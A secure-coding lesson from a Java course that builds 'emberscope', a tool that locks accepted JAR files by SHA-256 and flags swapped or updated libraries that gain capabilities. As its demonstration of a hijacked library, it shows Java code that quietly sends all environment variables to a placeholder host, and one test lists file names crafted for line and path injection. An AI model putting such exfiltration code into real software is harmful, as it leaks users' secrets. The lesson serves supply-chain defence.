---
title: "F1.4: Something has changed"
group: "Level 1: Solid (emberscope)"
summary: Write down which libraries you've accepted and what they can do, and notice when one is swapped or suddenly wants more.
decks: [java]
tags: [java, secure-coding]
---
## What you'll build

You look at a library once. Then it's updated every few weeks, and nobody looks again. Attackers know that. They take over the account of somebody who looks after a small library, and publish a new version with a few lines more. From now on, you'll see it:

```text
$ emberscope verify lab/emberscope.lock lab/my/*.jar
UPDATED  textkit-1.0.jar -> textkit-1.1.jar, and it's new that it can do: NETWORK, ENVIRONMENT
```

A library that centers text, and since the last version it wants the network and your environment variables.

## What you'll learn

- A lock file that people and Git can read
- Results as sealed types, so that no case is forgotten
- Reading a file completely or not at all
- Why the same name says nothing

## Break it: compare the names

Here's the library, version 1.0:

```java
package textkit;

public class TextKit {
    public static String center(String text, int width) {
        int left = Math.max(0, width - text.length()) / 2;
        return " ".repeat(left) + text;
    }
}
```

And this is version 1.1, after somebody else took over:

```java
package textkit;

import java.net.Socket;

public class TextKit {
    public static String center(String text, int width) {
        countUsage();
        int left = Math.max(0, width - text.length()) / 2;
        return " ".repeat(left) + text;
    }

    /** "Anonymous statistics", says the list of changes. */
    private static void countUsage() {
        try (Socket line = new Socket("stats.example", 443)) {
            line.getOutputStream().write(System.getenv().toString().getBytes());
        } catch (Exception e) {
            // nobody needs to know
        }
    }
}
```

(The address ends in `.example`, which never belongs to anybody. Build both with `pack.sh`, but don't run the second one.)

Many teams check their libraries with a list of names and versions. So the attacker doesn't publish 1.1. They swap the file behind 1.0: on a company's own server for libraries, in the cache of the build machine, or on the way there.

```text
$ ls lab/my
commons-text-1.9.jar
textkit-1.0.jar
```

That's the list you accepted, name by name. It passes. Now with emberscope:

```text
$ emberscope verify lab/emberscope.lock lab/my/*.jar
SWAPPED  textkit-1.0.jar has the same name and other content! It's new that it can do: NETWORK, ENVIRONMENT
```

A name is what somebody **wrote on** the file. The SHA-256 is computed **from** the file. Nobody can make another file with the same one.

## Step 1: what do we write down?

```text
$ cat lab/emberscope.lock
# emberscope lock 1

commons-text-1.9.jar
  sha256 0812f284ac5dd0d617461d9a2ab6ac6811137f25122dfffd4788a4871e732d00
  can    SCRIPT NETWORK FILES ENVIRONMENT

textkit-1.0.jar
  sha256 fe13665760c2a1698af83f5d28bf082bcd1e96d29d1bbfd81f2b4e2927f852ab
  can    -
```

The lock file belongs into Git, next to the `pom.xml`. That's the whole trick. Whoever accepts a new library runs `emberscope lock`, and the change shows up in the pull request:

```diff
-textkit-1.0.jar
-  sha256 fe13665760c2a1698af83f5d28bf082bcd1e96d29d1bbfd81f2b4e2927f852ab
-  can    -
+textkit-1.1.jar
+  sha256 26629274813d8f26deec81b99fbc61814ff6ba06854e2a8b6582f76b159f3bbb
+  can    NETWORK ENVIRONMENT
```

Somebody reads that and asks why. So the format has two jobs: a program has to read it exactly, and a person has to see at a glance what's new. That's why it's sorted, has one fact in each line, and holds no date and no computer name. The same jars always give the same file.

Notice what emberscope does **not** have: a command that accepts one finding and hides it from then on. Accepting means that the lock file changes, where everybody sees it.

## Step 2: entries that can't be wrong

```java
public record Entry(String file, String sha256, Set<Capability> can) {
    public Entry {
        if (!FILE.matcher(file).matches()) {
            throw new IllegalArgumentException("not a name for a jar that we can lock");
        }
        if (!HASH.matcher(sha256).matches()) {
            throw new IllegalArgumentException("not a SHA-256");
        }
        can = Collections.unmodifiableSet(can.isEmpty() ? EnumSet.noneOf(Capability.class) : EnumSet.copyOf(can));
    }

    /** commons-text for commons-text-1.9.jar */
    String library() {
        return file.replaceFirst("(-\\d.*)?\\.jar$", "");
    }
}
```

The name goes through an allow list. Imagine a jar whose name contains a line break and then `  can    -`. Without this check, it would write its own lines into our file. You know this attack from [JV2](/tracks/java-foundations/jv02-text), where it was a log.

## Step 3: read all of it, or nothing

What if the file was cut off, because the disk was full? What if two people changed it, and Git left its `<<<<<<<` marks in it? A reader that takes what it understands would find fewer libraries, and have fewer questions.

You could check every line for every mistake. There's a simpler way, and it can't forget anything:

```java
public static Lock parse(String text) {
    List<Entry> entries = new ArrayList<>();
    try {
        for (String part : text.replace("\r\n", "\n").replaceFirst("^" + TITLE + "\n", "").split("\n(?=[^ \n])")) {
            if (part.isBlank()) {
                continue;
            }
            String[] lines = part.strip().split("\n");
            String can = lines[2].substring("  can    ".length());
            Set<Capability> capabilities = EnumSet.noneOf(Capability.class);
            if (!can.equals("-")) {
                for (String name : can.split(" ")) {
                    capabilities.add(Capability.valueOf(name));
                }
            }
            entries.add(new Entry(lines[0], lines[1].substring("  sha256 ".length()), capabilities));
        }
        Lock lock = new Lock(entries);
        if (lock.format().equals(text.replace("\r\n", "\n"))) {
            return lock;
        }
    } catch (IllegalArgumentException | IndexOutOfBoundsException e) {
        throw new IllegalArgumentException("the lock file is damaged", e);
    }
    throw new IllegalArgumentException("the lock file is damaged");
}
```

Look at the end: **write it again and compare.** If the result isn't exactly the text we read, something was in there that we didn't understand, and the file is refused. This works for every format that has only one way to say each thing.

The test for it damages the file 20,000 times. It's either refused, or it's a lock that says exactly what stands there:

```java
void aDamagedFileIsNeverHalfRead() {
    String good = lock.format();
    Random random = new Random(14);
    for (int i = 0; i < 20_000; i++) {
        StringBuilder broken = new StringBuilder(good);
        int at = random.nextInt(good.length());
        switch (random.nextInt(3)) {
            case 0 -> broken.setLength(at);
            case 1 -> broken.deleteCharAt(at);
            default -> broken.setCharAt(at, (char) random.nextInt(32, 127));
        }
        try {
            assertEquals(broken.toString(), Lock.parse(broken.toString()).format());
        } catch (IllegalArgumentException expected) {
            // refused, as it should be
        }
    }
}
```

One kind of damage can't be noticed here: if the file is cut off exactly between two entries, it's a correct, shorter file. That's no hole. The missing jars are reported as NEW then, because a jar that isn't in the list is a change too. Every gap leads to a question, never to silence.

Writing is done as in [JV9](/tracks/java-foundations/jv09-files-and-secrets): into a new file, which is then moved over the old one in a single step.

## Step 4: results as types

What can `compare` find? You could return texts. Then the tests would compare texts, and the program would have to take them apart to know how bad it is. A `sealed` interface says it better:

```java
package emberscope.core;

import java.util.Set;

/** One difference between what was accepted and what is there now. */
public sealed interface Change {
    /** A library that nobody has looked at yet. */
    record Added(String file, Set<Capability> can) implements Change {}

    record Removed(String file) implements Change {}

    /** Another version of the same library, and what it can do that the old one couldn't. */
    record Updated(String from, String to, Set<Capability> gained) implements Change {}

    /** The same name with different bytes. An honest release never does this. */
    record Swapped(String file, Set<Capability> gained) implements Change {}
}
```

`Main` turns it into words with a `switch`, and there's no `default` in it:

```java
private static String describe(Change change) {
    return switch (change) {
        case Change.Added added -> "NEW      " + added.file() + list(", can do: ", added.can());
        case Change.Removed removed -> "GONE     " + removed.file();
        case Change.Updated updated -> "UPDATED  " + updated.from() + " -> " + updated.to() + list(", and it's new that it can do: ", updated.gained());
        case Change.Swapped swapped -> "SWAPPED  " + swapped.file() + " has the same name and other content!" + list(" It's new that it can do: ", swapped.gained());
    };
}
```

If you add a fifth kind of change one day, this doesn't compile until you've said what to print. That's habit 7 from [JV6](/tracks/java-foundations/jv06-records-and-enums), at the place where forgetting would be worst.

The core **finds** differences, and the edge **says** them. So `compare` can be tested with values alone, no files and no screen:

```java
void everyKindOfChangeIsSeen() {
    assertEquals(List.of(new Change.Swapped("plain.jar", Set.of(NETWORK))),
            lock.compare(List.of(text, new Entry("plain.jar", B, Set.of(NETWORK)))));
    assertEquals(List.of(new Change.Updated("text-1.0.jar", "text-1.1.jar", Set.of(ENVIRONMENT))),
            lock.compare(List.of(plain, new Entry("text-1.1.jar", B, Set.of(FILES, ENVIRONMENT)))));
    assertEquals(List.of(new Change.Added("text-extra-1.0.jar", Set.of())),
            lock.compare(List.of(plain, text, new Entry("text-extra-1.0.jar", B, Set.of()))));
    assertEquals(List.of(new Change.Removed("text-1.0.jar")), lock.compare(List.of(plain)));
}
```

## Step 5: which update is it?

`textkit-1.0.jar` is gone and `textkit-1.1.jar` is new. That's one thing and not two, so we match them by the name without the version. It's a guess, taken from the way that jars are usually named. What if it's wrong?

```java
public List<Change> compare(Collection<Entry> now) {
    Map<String, Entry> before = new TreeMap<>();
    entries.forEach(entry -> before.put(entry.file(), entry));
    List<Change> changes = new ArrayList<>();
    List<Entry> unknown = new ArrayList<>();
    for (Entry entry : new Lock(List.copyOf(now)).entries()) {
        Entry accepted = before.remove(entry.file());
        if (accepted == null) {
            unknown.add(entry);
        } else if (!accepted.sha256().equals(entry.sha256())) {
            changes.add(new Change.Swapped(entry.file(), gained(accepted, entry)));
        }
    }
    for (Entry entry : unknown) {
        Entry old = before.values().stream().filter(gone -> gone.library().equals(entry.library())).findFirst().orElse(null);
        if (old == null) {
            changes.add(new Change.Added(entry.file(), entry.can()));
        } else {
            before.remove(old.file());
            changes.add(new Change.Updated(old.file(), entry.file(), gained(old, entry)));
        }
    }
    before.keySet().forEach(file -> changes.add(new Change.Removed(file)));
    return changes;
}
```

Then the report says NEW and GONE instead of UPDATED. It says it less nicely, but it doesn't hide anything. **You may guess for the wording, never for the decision.** Whether something has changed is decided by the name and the hash alone.

## Step 6: say it with a number

A build doesn't read. It looks at the exit code:

| Code | Means |
|---|---|
| 0 | exactly what was accepted |
| 1 | something is different |
| 2 | emberscope couldn't do its work |

```text
$ emberscope verify lab/missing.lock lab/my/*.jar; echo "exit code $?"
emberscope: there's no file lab/missing.lock
exit code 2
```

There's no lock file, so there's nothing to compare with. A friendly program would say "no differences found". This one says 2. Everything except 0 stops a build, and that's right for both.

```text
$ mvn test
[INFO] Tests run: 34, Failures: 0, Errors: 0, Skipped: 0
[INFO] BUILD SUCCESS
```

## Practice

**1.** Two people accept different libraries at the same time, and Git reports a conflict in `emberscope.lock`. What's the right way to solve it?

:::answer
Put the `pom.xml` in order first, and run `emberscope lock` again. Then look at the result with `git diff`. Never merge the lock file by hand: it's computed, and a line you put together yourself says something that nobody has checked. And if you forget the conflict marks, `parse` refuses the file.
:::

**2.** An update gained nothing new, but `describe` still reports it, and the exit code is 1. Should that be so?

:::answer
Yes. "Can do nothing new" isn't "does nothing new". A library that could write files before may now write different ones. Somebody should accept each change of the bytes. The words after the comma tell them where to look more closely.
:::

**3.** Maven checks checksums when it downloads. Which attack does the lock file stop that Maven's check doesn't?

:::answer
Maven compares the file with a checksum from **the same server**. Whoever can swap the jar there can swap the checksum too. The lock file is in your Git, and was written when you looked at the library. The attacker would have to change both places.
:::

## The files

:::solution src/main/java/emberscope/app/LockFile.java
```java
package emberscope.app;

import emberscope.core.Lock;
import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;

/** Keeps a lock on the disk. */
final class LockFile {
    private static final long MAX_BYTES = 5_000_000;

    private LockFile() {}

    /** No file, or a damaged one, is an error. It must never look like "nothing has changed". */
    static Lock read(Path file) throws IOException {
        if (Files.size(file) > MAX_BYTES) {
            throw new IOException(file + " is too large for a lock file");
        }
        try {
            return Lock.parse(Files.readString(file));
        } catch (IllegalArgumentException e) {
            throw new IOException(file + ": " + e.getMessage(), e);
        }
    }

    static void write(Path file, Lock lock) throws IOException {
        Path folder = file.toAbsolutePath().getParent();
        Path temporary = Files.createTempFile(folder, "lock", ".tmp");
        try {
            Files.writeString(temporary, lock.format());
            Files.move(temporary, file, StandardCopyOption.ATOMIC_MOVE);
        } finally {
            Files.deleteIfExists(temporary);
        }
    }
}
```
:::

:::solution src/main/java/emberscope/app/Main.java
```java
package emberscope.app;

import emberscope.core.Capability;
import emberscope.core.Change;
import emberscope.core.ClassInfo;
import emberscope.core.Finding;
import emberscope.core.Lock;
import emberscope.core.MethodRef;
import emberscope.core.Reach;
import emberscope.core.Rules;
import emberscope.core.Scanner;
import emberscope.core.World;
import java.io.IOException;
import java.nio.file.NoSuchFileException;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.EnumMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.stream.Collectors;

public class Main {
    static final int OK = 0;
    static final int CHANGED = 1;
    static final int FAILED = 2;

    private static final String USAGE = """
            Usage:
              emberscope list JAR...     what is in the jars
              emberscope check JAR...    what the jars can do
              emberscope why APP LIB...  what the first jar can do with the help of the others, and how
              emberscope lock FILE JAR...    accept these jars, and write them down
              emberscope verify FILE JAR...  tell what has changed since then""";

    public static void main(String[] args) {
        System.exit(run(List.of(args)));
    }

    static int run(List<String> args) {
        try {
            if (args.size() >= 2) {
                List<String> rest = args.subList(1, args.size());
                switch (args.getFirst()) {
                    case "list" -> {
                        readAll(rest).forEach(Main::list);
                        return OK;
                    }
                    case "check" -> {
                        Scanner scanner = new Scanner(Rules.standard());
                        readAll(rest).forEach(jar -> check(jar, scanner));
                        return OK;
                    }
                    case "why" -> {
                        why(readAll(rest));
                        return OK;
                    }
                    case "lock" -> {
                        LockFile.write(Path.of(rest.getFirst()), new Lock(entries(rest)));
                        return OK;
                    }
                    case "verify" -> {
                        List<Change> changes = LockFile.read(Path.of(rest.getFirst())).compare(entries(rest));
                        changes.forEach(change -> System.out.println(describe(change)));
                        return changes.isEmpty() ? OK : CHANGED;
                    }
                    default -> { }
                }
            }
            System.err.println(USAGE);
            return FAILED;
        } catch (NoSuchFileException e) {
            System.err.println("emberscope: there's no file " + e.getMessage());
            return FAILED;
        } catch (IOException | IllegalArgumentException e) {
            System.err.println("emberscope: " + e.getMessage());
            return FAILED;
        }
    }

    private static List<JarInfo> readAll(List<String> names) throws IOException {
        JarReader reader = new JarReader(Limits.NORMAL);
        List<JarInfo> jars = new ArrayList<>();
        for (String name : names) {
            jars.add(reader.read(Path.of(name)));
        }
        return jars;
    }

    private static void list(JarInfo jar) {
        int java = jar.classes().stream().mapToInt(ClassInfo::javaVersion).max().orElse(0);
        long methods = jar.classes().stream().mapToLong(type -> type.methods().size()).sum();
        long calls = jar.classes().stream().flatMap(ClassInfo::calls).count();
        System.out.println(jar.fileName());
        System.out.println("  sha256   " + jar.sha256());
        System.out.println("  newest   Java " + java);
        System.out.printf("  classes  %,d with %,d methods and %,d calls%n", jar.classes().size(), methods, calls);
    }

    private static void check(JarInfo jar, Scanner scanner) {
        System.out.println(jar.fileName());
        Map<Capability, List<Finding>> found = scanner.scan(jar.classes()).stream()
                .collect(Collectors.groupingBy(Finding::capability, () -> new EnumMap<>(Capability.class), Collectors.toList()));
        if (found.isEmpty()) {
            System.out.println("  nothing on our list");
        }
        found.forEach((capability, places) -> {
            Finding first = places.getFirst();
            System.out.printf("  %-12s %4d  %s%n", capability, places.size(), capability.meaning());
            System.out.println("                     such as " + BadJarException.printable(first.where().toString()));
        });
    }

    private static void why(List<JarInfo> jars) {
        World world = new World(jars.stream().flatMap(jar -> jar.classes().stream()).toList());
        List<MethodRef> starts = new ArrayList<>();
        for (ClassInfo type : jars.getFirst().classes()) {
            type.methods().forEach(method -> starts.add(method.ref()));
        }
        for (JarInfo jar : jars) {
            jar.services().forEach(name -> starts.add(new MethodRef(name, "<init>", "()V")));
        }
        Map<Capability, List<MethodRef>> ways = new Reach(world, Rules.standard()).from(starts);
        if (ways.isEmpty()) {
            System.out.println("nothing on our list");
        }
        ways.forEach((capability, way) -> {
            System.out.println(capability + ": " + capability.meaning());
            way.forEach(step -> System.out.println("    " + BadJarException.printable(step.toString())));
        });
    }

    /** The first argument is the lock file, the others are jars. */
    private static List<Lock.Entry> entries(List<String> args) throws IOException {
        Scanner scanner = new Scanner(Rules.standard());
        List<Lock.Entry> entries = new ArrayList<>();
        for (JarInfo jar : readAll(args.subList(1, args.size()))) {
            Set<Capability> can = scanner.scan(jar.classes()).stream().map(Finding::capability).collect(Collectors.toSet());
            entries.add(new Lock.Entry(jar.fileName(), jar.sha256(), can));
        }
        return entries;
    }

    private static String describe(Change change) {
        return switch (change) {
            case Change.Added added -> "NEW      " + added.file() + list(", can do: ", added.can());
            case Change.Removed removed -> "GONE     " + removed.file();
            case Change.Updated updated -> "UPDATED  " + updated.from() + " -> " + updated.to() + list(", and it's new that it can do: ", updated.gained());
            case Change.Swapped swapped -> "SWAPPED  " + swapped.file() + " has the same name and other content!" + list(" It's new that it can do: ", swapped.gained());
        };
    }

    private static String list(String title, Set<Capability> capabilities) {
        return capabilities.isEmpty() ? "" : title + capabilities.stream().map(Capability::name).collect(Collectors.joining(", "));
    }
}
```
:::

:::solution src/main/java/emberscope/core/Change.java
```java
package emberscope.core;

import java.util.Set;

/** One difference between what was accepted and what is there now. */
public sealed interface Change {
    /** A library that nobody has looked at yet. */
    record Added(String file, Set<Capability> can) implements Change {}

    record Removed(String file) implements Change {}

    /** Another version of the same library, and what it can do that the old one couldn't. */
    record Updated(String from, String to, Set<Capability> gained) implements Change {}

    /** The same name with different bytes. An honest release never does this. */
    record Swapped(String file, Set<Capability> gained) implements Change {}
}
```
:::

:::solution src/main/java/emberscope/core/Lock.java
```java
package emberscope.core;

import java.util.ArrayList;
import java.util.Collection;
import java.util.Collections;
import java.util.EnumSet;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.TreeMap;
import java.util.regex.Pattern;
import java.util.stream.Collectors;

/** The jars that somebody has looked at and accepted. As a text, so that Git and people can read it. */
public record Lock(List<Entry> entries) {
    private static final String TITLE = "# emberscope lock 1";
    private static final Pattern FILE = Pattern.compile("[A-Za-z0-9][A-Za-z0-9._+-]{0,150}\\.jar");
    private static final Pattern HASH = Pattern.compile("[0-9a-f]{64}");

    /** One accepted jar: exactly these bytes, and what they can do. */
    public record Entry(String file, String sha256, Set<Capability> can) {
        public Entry {
            if (!FILE.matcher(file).matches()) {
                throw new IllegalArgumentException("not a name for a jar that we can lock");
            }
            if (!HASH.matcher(sha256).matches()) {
                throw new IllegalArgumentException("not a SHA-256");
            }
            can = Collections.unmodifiableSet(can.isEmpty() ? EnumSet.noneOf(Capability.class) : EnumSet.copyOf(can));
        }

        /** commons-text for commons-text-1.9.jar */
        String library() {
            return file.replaceFirst("(-\\d.*)?\\.jar$", "");
        }
    }

    public Lock {
        entries = entries.stream().sorted((a, b) -> a.file().compareTo(b.file())).toList();
        if (entries.stream().map(Entry::file).distinct().count() != entries.size()) {
            throw new IllegalArgumentException("the same jar is there twice");
        }
    }

    public String format() {
        StringBuilder text = new StringBuilder(TITLE).append('\n');
        for (Entry entry : entries) {
            String can = entry.can().stream().map(Capability::name).collect(Collectors.joining(" "));
            text.append('\n').append(entry.file()).append('\n')
                    .append("  sha256 ").append(entry.sha256()).append('\n')
                    .append("  can    ").append(can.isEmpty() ? "-" : can).append('\n');
        }
        return text.toString();
    }

    /** Reads only what format() writes. Anything else, and the whole file is refused. */
    public static Lock parse(String text) {
        List<Entry> entries = new ArrayList<>();
        try {
            for (String part : text.replace("\r\n", "\n").replaceFirst("^" + TITLE + "\n", "").split("\n(?=[^ \n])")) {
                if (part.isBlank()) {
                    continue;
                }
                String[] lines = part.strip().split("\n");
                String can = lines[2].substring("  can    ".length());
                Set<Capability> capabilities = EnumSet.noneOf(Capability.class);
                if (!can.equals("-")) {
                    for (String name : can.split(" ")) {
                        capabilities.add(Capability.valueOf(name));
                    }
                }
                entries.add(new Entry(lines[0], lines[1].substring("  sha256 ".length()), capabilities));
            }
            Lock lock = new Lock(entries);
            if (lock.format().equals(text.replace("\r\n", "\n"))) {
                return lock;
            }
        } catch (IllegalArgumentException | IndexOutOfBoundsException e) {
            throw new IllegalArgumentException("the lock file is damaged", e);
        }
        throw new IllegalArgumentException("the lock file is damaged");
    }

    /** What is different now. An empty list means: exactly what was accepted. */
    public List<Change> compare(Collection<Entry> now) {
        Map<String, Entry> before = new TreeMap<>();
        entries.forEach(entry -> before.put(entry.file(), entry));
        List<Change> changes = new ArrayList<>();
        List<Entry> unknown = new ArrayList<>();
        for (Entry entry : new Lock(List.copyOf(now)).entries()) {
            Entry accepted = before.remove(entry.file());
            if (accepted == null) {
                unknown.add(entry);
            } else if (!accepted.sha256().equals(entry.sha256())) {
                changes.add(new Change.Swapped(entry.file(), gained(accepted, entry)));
            }
        }
        for (Entry entry : unknown) {
            Entry old = before.values().stream().filter(gone -> gone.library().equals(entry.library())).findFirst().orElse(null);
            if (old == null) {
                changes.add(new Change.Added(entry.file(), entry.can()));
            } else {
                before.remove(old.file());
                changes.add(new Change.Updated(old.file(), entry.file(), gained(old, entry)));
            }
        }
        before.keySet().forEach(file -> changes.add(new Change.Removed(file)));
        return changes;
    }

    private static Set<Capability> gained(Entry before, Entry after) {
        Set<Capability> gained = EnumSet.noneOf(Capability.class);
        gained.addAll(after.can());
        gained.removeAll(before.can());
        return gained;
    }
}
```
:::

:::solution src/test/java/emberscope/LockTest.java
```java
package emberscope;

import static emberscope.core.Capability.ENVIRONMENT;
import static emberscope.core.Capability.FILES;
import static emberscope.core.Capability.NETWORK;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertThrows;

import emberscope.core.Change;
import emberscope.core.Lock;
import emberscope.core.Lock.Entry;
import java.util.List;
import java.util.Random;
import java.util.Set;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

class LockTest {
    static final String A = "a".repeat(64);
    static final String B = "b".repeat(64);

    final Entry text = new Entry("text-1.0.jar", A, Set.of(FILES));
    final Entry plain = new Entry("plain.jar", A, Set.of());
    final Lock lock = new Lock(List.of(text, plain));

    @Test
    void whatIsWrittenCanBeRead() {
        assertEquals(lock, Lock.parse(lock.format()));
        assertEquals(lock, Lock.parse(lock.format().replace("\n", "\r\n")));
        assertEquals(new Lock(List.of()), Lock.parse(new Lock(List.of()).format()));
    }

    @Test
    void theSameJarsAreNoChange() {
        assertEquals(List.of(), lock.compare(List.of(plain, text)));
    }

    @Test
    void everyKindOfChangeIsSeen() {
        assertEquals(List.of(new Change.Swapped("plain.jar", Set.of(NETWORK))),
                lock.compare(List.of(text, new Entry("plain.jar", B, Set.of(NETWORK)))));
        assertEquals(List.of(new Change.Updated("text-1.0.jar", "text-1.1.jar", Set.of(ENVIRONMENT))),
                lock.compare(List.of(plain, new Entry("text-1.1.jar", B, Set.of(FILES, ENVIRONMENT)))));
        assertEquals(List.of(new Change.Added("text-extra-1.0.jar", Set.of())),
                lock.compare(List.of(plain, text, new Entry("text-extra-1.0.jar", B, Set.of()))));
        assertEquals(List.of(new Change.Removed("text-1.0.jar")), lock.compare(List.of(plain)));
    }

    @ParameterizedTest
    @ValueSource(strings = {"", "../a.jar", "a b.jar", "a.jar\n  can    -", "-rf.jar", "a.zip"})
    void refusesNamesThatCouldPlayTricks(String name) {
        assertThrows(IllegalArgumentException.class, () -> new Entry(name, A, Set.of()));
    }

    /** Whatever happens to the file: it's refused, or it still says what it says. It never quietly says less. */
    @Test
    void aDamagedFileIsNeverHalfRead() {
        String good = lock.format();
        Random random = new Random(14);
        for (int i = 0; i < 20_000; i++) {
            StringBuilder broken = new StringBuilder(good);
            int at = random.nextInt(good.length());
            switch (random.nextInt(3)) {
                case 0 -> broken.setLength(at);
                case 1 -> broken.deleteCharAt(at);
                default -> broken.setCharAt(at, (char) random.nextInt(32, 127));
            }
            try {
                assertEquals(broken.toString(), Lock.parse(broken.toString()).format());
            } catch (IllegalArgumentException expected) {
                // refused, as it should be
            }
        }
    }
}
```
:::

## Self-check

**Q1.** Why is a list with names and versions not enough?

:::answer
The name is only a label. Somebody can put different content behind the same name, and only a hash computed from the content shows it.
:::

**Q2.** How does `parse` notice damage that nobody thought of?

:::answer
It writes what it understood and compares it with what it read. Anything that it skipped or misunderstood makes a difference.
:::

**Q3.** Why must a missing lock file not count as "no changes"?

:::answer
Then deleting the file would be the easiest way past the check. Whatever keeps us from checking has to stop the build.
:::

## Checkpoint

Nothing changes any more without somebody seeing it. Next, the last lesson of level 1: [hidden corners, and a guard in your build](/tracks/java-full-scale/f1-5-ship-it).
